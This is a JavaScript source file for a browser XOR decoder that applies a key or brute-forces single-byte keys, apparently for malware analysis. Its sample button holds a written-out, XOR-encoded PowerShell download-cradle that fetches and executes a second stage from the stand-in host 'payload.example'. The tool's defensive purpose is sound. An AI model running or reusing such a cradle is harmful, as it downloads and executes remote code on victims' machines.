import { bruteforceSingleByte, bytesToHex, bytesToText, parseBytes, preview, xorBytes } from "../lib/xor.js";
import { $, copyButton, download, empty, errorBox, h, live, pill } from "../ui.js";

const MAX_BYTES = 2 * 1024 * 1024;
let expanded = null;

function outputPanel(title, bytes, filename) {
  const text = bytesToText(bytes);
  const hexText = bytesToHex(bytes, " ");
  return h(
    "div.panel",
    {},
    h(
      "div.toolbar.top",
      {},
      h("h2", {}, title),
      h("span.spacer"),
      copyButton(text, "Copy text"),
      copyButton(hexText, "Copy hex"),
      h("button.small", { type: "button", onclick: () => download(filename, new Blob([bytes]), "application/octet-stream") }, "Download bytes"),
    ),
    h("pre.big-output.scroll", {}, text),
    h("p.hint", {}, "Hex"),
    h("pre.big-output.scroll.mono", {}, hexText.length > 60000 ? hexText.slice(0, 60000) + " …" : hexText),
  );
}

function render() {
  const results = $("#results");
  const mode = $("#mode").value;
  $("#key-row").hidden = mode !== "key";
  const raw = $("#input").value;
  if (!raw.trim()) return results.replaceChildren(empty("Paste data above, or load the sample."));
  let data;
  try {
    data = parseBytes(raw, $("#format").value);
  } catch (e) {
    return results.replaceChildren(errorBox(e.message));
  }
  if (!data.length) return results.replaceChildren(empty("No bytes to decode."));
  if (data.length > MAX_BYTES) data = data.subarray(0, MAX_BYTES);

  if (mode === "key") {
    if (!$("#key").value.trim()) return results.replaceChildren(empty("Enter the key to apply."));
    let key;
    try {
      key = parseBytes($("#key").value, $("#key-format").value);
      if (!key.length) throw new Error("The key is empty.");
    } catch (e) {
      return results.replaceChildren(errorBox(`Key: ${e.message}`));
    }
    return results.replaceChildren(outputPanel(`Output (${data.length.toLocaleString()} bytes, key ${bytesToHex(key, " ")})`, xorBytes(data, key), "xor-output.bin"));
  }

  const top = bruteforceSingleByte(data, 10);
  if (expanded != null && !top.some((r) => r.key === expanded)) expanded = null;
  const rows = top.map((r, i) =>
    h(
      "tr",
      {},
      h("td", {}, String(i + 1)),
      h("td.mono", {}, r.keyHex),
      h("td", {}, String(r.score)),
      h("td", {}, `${Math.round(r.printable * 100)}%`),
      h("td", {}, r.markers.length ? r.markers.map((m) => pill("medium", m)) : "–"),
      h("td.mono", {}, preview(r.bytes, 80)),
      h("td", {}, h("button.small.ghost", { type: "button", "aria-pressed": String(expanded === r.key), onclick: () => { expanded = expanded === r.key ? null : r.key; render(); } }, expanded === r.key ? "Hide" : "Show")),
    ),
  );
  const chosen = top.find((r) => r.key === expanded);
  results.replaceChildren(
    h(
      "div.panel",
      {},
      h("h2", {}, `Top 10 of 256 single-byte keys (${data.length.toLocaleString()} bytes)`),
      h(
        "div.table-wrap",
        {},
        h(
          "table.data",
          {},
          h("thead", {}, h("tr", {}, ["#", "Key", "Score", "Printable", "Markers", "Preview", ""].map((t) => h("th", { scope: "col" }, t)))),
          h("tbody", {}, rows),
        ),
      ),
      h("p.hint", {}, "Printable is measured over non-NUL bytes. Click Show to see the full output for a key."),
    ),
    chosen ? outputPanel(`Output with key ${chosen.keyHex}`, chosen.bytes, `xor-${chosen.keyHex}.bin`) : null,
  );
}

$("#sample").addEventListener("click", () => {
  const plain = new TextEncoder().encode("powershell -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://payload.example/stage2.bin')\"");
  $("#input").value = bytesToHex(xorBytes(plain, 0x5a), " ");
  $("#format").value = "hex";
  $("#mode").value = "brute";
  expanded = 0x5a;
  render();
});

live([$("#input"), $("#format"), $("#mode"), $("#key"), $("#key-format")], render);
